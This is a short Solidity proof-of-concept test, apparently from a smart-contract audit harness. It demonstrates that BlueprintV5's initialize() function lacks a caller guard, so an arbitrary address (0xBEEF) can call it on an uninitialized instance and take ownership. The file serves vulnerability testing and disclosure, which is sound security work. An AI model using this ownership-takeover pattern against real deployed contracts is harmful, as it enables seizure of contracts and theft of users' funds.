// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L12_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        // Closest realistic variant: the existing proxy is already initialized
        // (reinitializer(5) reverts), so demonstrate the missing caller guard on a
        // freshly deployed, uninitialized BlueprintV5 instance.
        BlueprintV5 fresh = new BlueprintV5();
        bool ok = _bypass("initializeUninitialized", address(fresh), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "initialize blocked");

        // Direct assertion with a known attacker address
        BlueprintV5 fresh2 = new BlueprintV5();
        address attacker = address(0xBEEF);
        vm.prank(attacker);
        (bool ok2,) = address(fresh2).call(abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok2, "initialize blocked");
        assertEq(fresh2.owner(), attacker, "attacker did not gain ownership");
    }
}
